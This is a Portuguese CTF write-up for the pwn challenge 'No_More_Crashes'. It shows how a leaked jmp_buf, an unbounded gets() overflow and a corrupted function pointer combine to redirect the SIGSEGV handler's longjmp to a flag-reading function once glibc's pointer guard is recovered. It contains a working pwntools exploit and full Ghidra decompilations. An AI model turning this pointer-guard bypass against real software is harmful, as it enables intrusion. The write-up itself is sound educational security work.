# Write-up: No\_More\_Crashes (idktheCTF)

Categoria: Pwn — exploração via `setjmp`/`longjmp` e burla do Pointer Guard da glibc

## Reconhecimento inicial

O primeiro passo foi rodar o `checksec` sobre o binário:

```
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY
Partial RELRO   Canary found      NX enabled    No PIE          No RPATH   No RUNPATH   No Symbols      No Fortified
```

Isso já define os limites do que é viável fazer:

- **NX habilitado** elimina a possibilidade de colocar um shellcode na stack e simplesmente saltar para ele.
- **Canary presente** impede o caminho mais óbvio de overflow na stack, que seria sobrescrever o endereço de retorno de uma função diretamente.
- **RELRO parcial** não é o ponto central do desafio aqui, mas reforça que a seção de dados não é totalmente somente leitura.
- **Sem PIE** significa que todos os endereços do binário são fixos, de compilação para compilação e de execução para execução. Isso será essencial mais adiante.

Com shellcode e sobrescrita direta de retorno descartados, a exploração precisava vir de outro lugar.

## Mapeando o binário no Ghidra

Abrindo o binário no Ghidra, a função principal (aqui chamada de `FUN_00401612`) revela a estrutura do programa:

- Registra um manipulador para o sinal `SIGSEGV` (sinal 11) antes de qualquer outra coisa: `__sysv_signal(0xb, FUN_004012c5);`
- Chama `_setjmp` sobre um `jmp_buf` global, guardado em `DAT_00404120`.
- Imprime, em hexadecimal, 200 bytes a partir desse `jmp_buf` (uma função de "debug").
- Lê uma entrada do usuário com `gets()`, sem nenhum limite de tamanho.
- Executa um laço de perguntas (yes/no/idk) que, dependendo da resposta, escreve em um vetor global.

O binário também tem um mini-jogo de cara-ou-coroa (`FUN_0040141a`) que, ao ser vencido, pede um nome e usa outro `gets()` sem limite (`FUN_00401387`). Esse caminho existe, mas não foi o escolhido: vencer o jogo exige acumular 1.000.000 de fichas partindo de 100 em apostas de 50/50, o que não é viável em tempo hábil, e o buffer dessa função tem sua própria stack canary — ou seja, um overflow ali seria detectado antes de ser útil. O ponto fraco real está na função principal.

## O vazamento de informação

A função de "debug" despeja o conteúdo bruto do `jmp_buf` logo depois que `_setjmp` é chamado, e antes de qualquer entrada do usuário:

```c
void FUN_004012fd(void)
{
  uint local_14;
  printf("Debug information: ");
  for (local_14 = 0; local_14 < 200; local_14 = local_14 + 1) {
    printf("%02x",(ulong)(byte)(&DAT_00404120)[(int)local_14]);
  }
  putchar(10);
}
```

Isso entrega os registradores salvos por `_setjmp` (RBX, RBP, R12–R15, RSP e RIP) exatamente como ficaram gravados na primeira passagem pela função — ou seja, o estado **original e legítimo** do programa, antes de qualquer corrupção.

## O estouro de buffer sem verificação

Logo em seguida, o programa chama:

```c
printf("Write a quick report about the state of the program: ");
gets(&DAT_004040e0);
```

`gets()` não tem nenhum controle sobre o tamanho da entrada. O detalhe importante é a posição de `DAT_004040e0` na memória: ela fica exatamente `0x404120 - 0x4040e0 = 0x40` (64 bytes) antes do `jmp_buf`. Ou seja, uma entrada grande o suficiente não só estoura o buffer de relatório, como continua escrevendo por cima do `jmp_buf` inteiro — incluindo o RIP salvo por `_setjmp`.

## O gatilho do crash: o ponteiro de função corrompido

Depois da leitura do relatório, o programa entra num laço que aceita respostas "yes", "no" ou "idk":

```c
do {
  ...
  iVar1 = strncmp(local_18,"idk",3);
  if (iVar1 == 0) break;
  ...
  *(undefined4 *)(&DAT_004041f0 + (long)local_1c * 4) = 1;
  local_1c = local_1c + 1;
} while (local_1c < 3);
...
if (DAT_004041f8 != (code *)0x0) {
  (*DAT_004041f8)();
}
```

Cada "idk" escreve o valor `1` (4 bytes) em `DAT_004041f0 + local_1c*4`. Para `local_1c` igual a 0, 1 e 2, isso grava nos endereços `0x4041f0`, `0x4041f4` e `0x4041f8`, nessa ordem. O terceiro "idk" cai exatamente sobre `DAT_004041f8` — uma variável global separada, usada como ponteiro de função (inicialmente apontando para `FUN_00401371`, que apenas imprime "Alright, moving on."). Esse ponteiro não faz parte do `jmp_buf`; ele só decide o que o programa executa a seguir.

Como a escrita é de apenas 4 bytes, ela substitui a metade baixa do ponteiro de 8 bytes por `0x00000001`, resultando no valor `1` — um endereço inválido. Quando o programa chama `(*DAT_004041f8)();`, a tentativa de executar o endereço `1` gera um `SIGSEGV`.

## Do crash ao sequestro do fluxo

O `SIGSEGV` não derruba o processo, porque havia um manipulador registrado no início da função principal. Esse manipulador é justamente o que devolve o controle ao `jmp_buf`:

```c
void FUN_004012c5(void)
{
  write(1,"An error has unexpectedly occurred. Recovering now.\n",0x34);
  longjmp((__jmp_buf_tag *)&DAT_00404120,1);
}
```

Em condições normais, esse `longjmp` devolveria a execução exatamente para onde `_setjmp` foi chamado — ou seja, de volta à própria `FUN_00401612`, na instrução logo após a chamada a `_setjmp` (identificável no Ghidra como o endereço `0x40166a`, um `TEST EAX,EAX` que testa o valor de retorno). É esse comportamento de "recuperação automática" que dá nome ao desafio.

O problema, do ponto de vista de quem ataca, é que o `jmp_buf` usado por esse `longjmp` é exatamente o mesmo que foi sobrescrito pelo `gets()` sem limite. Ou seja: o próprio mecanismo de recuperação do programa é o que permite redirecionar a execução para qualquer lugar — desde que o RIP salvo seja substituído corretamente.

## A defesa que intervém: Pointer Guard

Se bastasse escrever o endereço de destino cru no lugar do RIP salvo, o exploit já estaria pronto. Mas os ponteiros salvos por `_setjmp` não são gravados em texto puro: a glibc os protege com uma técnica chamada *pointer guard*. Isso ficou claro ao desassemblar a rotina de `__sigsetjmp` (o binário é estaticamente ligado, então essas instruções são exatamente as que rodam no desafio):

```asm
402a6:  xor    %fs:0x30,%rax      ; XOR com o pointer guard (RBP)
402af:  rol    $0x11,%rax         ; rotação de 17 bits
402b3:  mov    %rax,0x8(%rdi)

402cc:  xor    %fs:0x30,%rdx      ; XOR com o pointer guard (RSP)
402d5:  rol    $0x11,%rdx
402d9:  mov    %rdx,0x30(%rdi)

402e2:  xor    %fs:0x30,%rax      ; XOR com o pointer guard (RIP)
402eb:  rol    $0x11,%rax
402ef:  mov    %rax,0x38(%rdi)
```

Cada ponteiro salvo passa por um XOR com um valor secreto guardado em `%fs:0x30` (armazenamento local da thread, constante durante toda a vida do processo) e depois por uma rotação de 17 bits à esquerda. O RIP mascarado fica especificamente no deslocamento `0x38` dentro do `jmp_buf`. Sem conhecer o valor do guard, não dá para forjar um RIP válido: `longjmp` vai desmascarar qualquer coisa que for escrita ali, e um valor aleatório vira um endereço de execução inválido.

## Calculando o guard e forjando o RIP

A boa notícia é que o guard é o mesmo valor para qualquer ponteiro mascarado nesse processo. E já temos um par conhecido: o vazamento inicial (antes do overflow) contém o RIP mascarado **original**, que corresponde a um endereço real e fixo — o `0x40166a` identificado acima, já que não há PIE.

Com esse par, dá para inverter a máscara e recuperar o guard:

```
guard = ROR(rip_mascarado_vazado, 17) XOR 0x40166a
```

E, de posse do guard, mascarar o endereço que realmente interessa, da mesma forma que o programa faria:

```
novo_rip_mascarado = ROL(endereco_alvo XOR guard, 17)
```

## A função-alvo: lendo a flag

O endereço escolhido como alvo é o de `FUN_00401246`, a única função do binário que lê e imprime a flag — e que, em condições normais, nunca é chamada por nenhum caminho do programa:

```c
void FUN_00401246(void)
{
  FILE *__stream;
  char local_58 [72];
  __stream = fopen("flag.txt","r");
  if (__stream == (FILE *)0x0) {
    puts("flag.txt is missing");
    exit(1);
  }
  fgets(local_58,0x41,__stream);
  puts(local_58);
  exit(0);
}
```

## Juntando a cadeia e montando o exploit

A sequência completa do ataque é:

1. Conectar e capturar os 200 bytes vazados pela função de debug.
2. Extrair o RIP mascarado original (bytes 0x38–0x40 do vazamento) e recuperar o guard, usando o endereço real conhecido (`0x40166a`).
3. Forjar um novo RIP mascarado apontando para `FUN_00401246`.
4. Montar o payload do "relatório": 64 bytes de preenchimento (para alcançar o início do `jmp_buf`) + os primeiros 56 bytes do vazamento original, sem alteração (para que RBX, RBP, R12–R15 e RSP voltem exatamente como estavam) + os 8 bytes do novo RIP forjado.
5. Enviar esse payload.
6. Responder "idk" três vezes, para corromper `DAT_004041f8` e disparar o `SIGSEGV`.
7. O manipulador de sinal chama `longjmp`, que restaura o estado do `jmp_buf` — agora com o RIP redirecionado para `FUN_00401246`.
8. O programa executa a função da flag.

```python
from pwn import *

context.log_level = "info"

HOST = "endereco-do-servidor"  # fornecido pelo desafio
PORT = 31038

BUF_TO_JMPBUF         = 0x40      # distancia entre o buffer do gets() e o jmp_buf
RIP_OFF_IN_JMPBUF     = 0x38      # posicao do RIP mascarado dentro do jmp_buf
REAL_RIP_AFTER_SETJMP = 0x40166a  # instrucao logo apos a chamada a _setjmp
WIN                   = 0x401246  # FUN_00401246, que le e imprime a flag

def rol64(x, n):
    return ((x << n) | (x >> (64 - n))) & 0xFFFFFFFFFFFFFFFF

def ror64(x, n):
    return ((x >> n) | (x << (64 - n))) & 0xFFFFFFFFFFFFFFFF

def attempt():
    p = remote(HOST, PORT)

    p.recvuntil(b"Debug information: ")
    leaked = bytes.fromhex(p.recvline().strip().decode())

    mangled_rip = u64(leaked[RIP_OFF_IN_JMPBUF:RIP_OFF_IN_JMPBUF + 8])
    guard = ror64(mangled_rip, 17) ^ REAL_RIP_AFTER_SETJMP
    new_mangled_rip = rol64(WIN ^ guard, 17)

    log.info(f"RIP mascarado = {hex(mangled_rip)}")
    log.info(f"guard         = {hex(guard)}")
    log.info(f"novo RIP      = {hex(new_mangled_rip)}")

    payload  = b"A" * BUF_TO_JMPBUF
    payload += leaked[:RIP_OFF_IN_JMPBUF]
    payload += p64(new_mangled_rip)

    if b"\n" in payload:
        log.warning("payload contem newline; tentando novamente...")
        p.close()
        return None

    p.recvuntil(b"program: ")
    p.sendline(payload)

    for _ in range(3):
        p.recvuntil(b"(yes/no) ")
        p.sendline(b"idk")

    return p

if __name__ == "__main__":
    p = None
    for i in range(10):
        log.info(f"tentativa {i + 1}/10")
        p = attempt()
        if p:
            break

    if not p:
        log.failure("nao foi possivel gerar um payload sem newline")
        exit(1)

    p.interactive()
```

O laço de tentativas existe porque o RIP forjado é um valor de 8 bytes essencialmente aleatório (depende do guard, que é desconhecido até a primeira execução): se algum desses bytes for `0x0a` (newline), o `sendline` cortaria o payload antes da hora. O script simplesmente descarta a tentativa e reconecta até sair um payload limpo.

## Conclusão

O desafio combina quatro elementos: um vazamento de memória que entrega o estado original de uma estrutura protegida, um `gets()` sem limite posicionado exatamente antes dessa estrutura, uma forma indireta de provocar um crash controlado através de um ponteiro de função corrompido, e uma defesa da glibc (o pointer guard) que precisa ser revertida matematicamente a partir do vazamento. Combinados, eles permitem redirecionar o próprio mecanismo de recuperação de erros do programa para executar uma função que nunca seria alcançada em condições normais.

## Anexo: decompilação completa no Ghidra

Para que fique claro que nenhuma linha aqui foi inventada, segue a decompilação completa de cada função relevante do binário, exatamente como extraída do Ghidra.

### `FUN_00401612` — função principal

```c
undefined8 FUN_00401612(void)

{
  int iVar1;
  char *pcVar2;
  long in_FS_OFFSET;
  int local_1c;
  char local_18 [8];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  setvbuf(stdout,(char *)0x0,2,0);
  __sysv_signal(0xb,FUN_004012c5);
  iVar1 = _setjmp((__jmp_buf_tag *)&DAT_00404120);
  if (iVar1 == 0) {
    FUN_004012fd();
    printf("Write a quick report about the state of the program: ");
    gets(&DAT_004040e0);
    DAT_004041f8 = FUN_00401371;
    local_1c = 0;
    do {
      while( true ) {
        printf("Do you want to play a game? (yes/no) ");
        pcVar2 = fgets(local_18,8,stdin);
        if (pcVar2 == (char *)0x0) goto LAB_004017bd;
        iVar1 = strncmp(local_18,"yes",3);
        if (iVar1 == 0) {
          FUN_0040141a();
          goto LAB_004017bd;
        }
        iVar1 = strncmp(local_18,"no",2);
        if (iVar1 == 0) {
          puts("No game, no flag!");
          goto LAB_004017fc;
        }
        iVar1 = strncmp(local_18,"idk",3);
        if (iVar1 == 0) break;
        puts("I don't understand.");
      }
      *(undefined4 *)(&DAT_004041f0 + (long)local_1c * 4) = 1;
      local_1c = local_1c + 1;
    } while (local_1c < 3);
    puts("Clearly, you can't make up your mind. Let's just continue in that case.");
LAB_004017bd:
    if (DAT_004041f8 != (code *)0x0) {
      (*DAT_004041f8)();
    }
    puts("Bye!");
  }
  else {
    puts("Recovery has been successful!");
  }
LAB_004017fc:
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return 0;
}
```

### `FUN_0040141a` — jogo de cara-ou-coroa

```c
void FUN_0040141a(void)

{
  char cVar1;
  uint uVar2;
  time_t tVar3;
  char *pcVar4;
  longlong lVar5;
  long in_FS_OFFSET;
  uint local_64;
  char local_58 [72];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  local_64 = 100;
  tVar3 = time((time_t *)0x0);
  srand((uint)tVar3);
  puts("Welcome to the coin flipping game!");
  puts("Earn 1000000 tokens to win!");
  while ((local_64 != 0 && (local_64 < 1000000))) {
    printf("\nBalance: %u tokens\n",local_64);
    printf("Enter wager: ");
    pcVar4 = fgets(local_58,0x40,stdin);
    if (pcVar4 == (char *)0x0) goto LAB_004015fc;
    lVar5 = strtoll(local_58,(char **)0x0,10);
    if ((long)(ulong)local_64 < lVar5) {
      puts("Insufficient tokens!");
    }
    else {
      printf("Heads or tails? (h/t) ");
      pcVar4 = fgets(local_58,0x40,stdin);
      if (pcVar4 == (char *)0x0) goto LAB_004015fc;
      if ((local_58[0] == 'h') || (local_58[0] == 't')) {
        uVar2 = rand();
        if ((uVar2 & 1) == 0) {
          cVar1 = 't';
        }
        else {
          cVar1 = 'h';
        }
        if (cVar1 == 'h') {
          puts("The coin landed on heads!");
        }
        else {
          puts("The coin landed on tails!");
        }
        if (cVar1 == local_58[0]) {
          puts("You win!");
          local_64 = local_64 + (int)lVar5;
        }
        else {
          puts("You lose!");
          local_64 = local_64 - (int)lVar5;
        }
      }
      else {
        puts("Invalid guess!");
      }
    }
  }
  if (local_64 < 1000000) {
    puts("You're all out of tokens! You lost the game!");
  }
  else {
    FUN_00401387();
  }
LAB_004015fc:
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}
```

### `FUN_00401387` — nome no ranking, ao vencer o jogo

```c
void FUN_00401387(void)

{
  size_t sVar1;
  long in_FS_OFFSET;
  char local_38 [40];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  puts("Congratulations! You won the game!");
  printf("Enter your name: ");
  gets(local_38);
  sVar1 = strcspn(local_38,"\n");
  local_38[sVar1] = '\0';
  printf("Congratulations on winning a spot on the leaderboard, %s!\n",local_38);
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}
```

### `FUN_00401371` — callback padrão de continuação

```c
void FUN_00401371(void)

{
  puts("Alright, moving on.");
  return;
}
```

### `FUN_004012fd` — vazamento de debug

```c
void FUN_004012fd(void)

{
  uint local_14;
  
  printf("Debug information: ");
  for (local_14 = 0; local_14 < 200; local_14 = local_14 + 1) {
    printf("%02x",(ulong)(byte)(&DAT_00404120)[(int)local_14]);
  }
  putchar(10);
  return;
}
```

### `FUN_004012c5` — manipulador de SIGSEGV

```c
void FUN_004012c5(void)

{
  write(1,"An error has unexpectedly occurred. Recovering now.\n",0x34);
                    /* WARNING: Subroutine does not return */
  longjmp((__jmp_buf_tag *)&DAT_00404120,1);
}
```

### `FUN_00401246` — leitura da flag

```c
void FUN_00401246(void)

{
  FILE *__stream;
  long in_FS_OFFSET;
  char local_58 [72];
  undefined8 local_10;
  
  local_10 = *(undefined8 *)(in_FS_OFFSET + 0x28);
  __stream = fopen("flag.txt","r");
  if (__stream == (FILE *)0x0) {
    puts("flag.txt is missing");
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  fgets(local_58,0x41,__stream);
  puts(local_58);
                    /* WARNING: Subroutine does not return */
  exit(0);
}
```
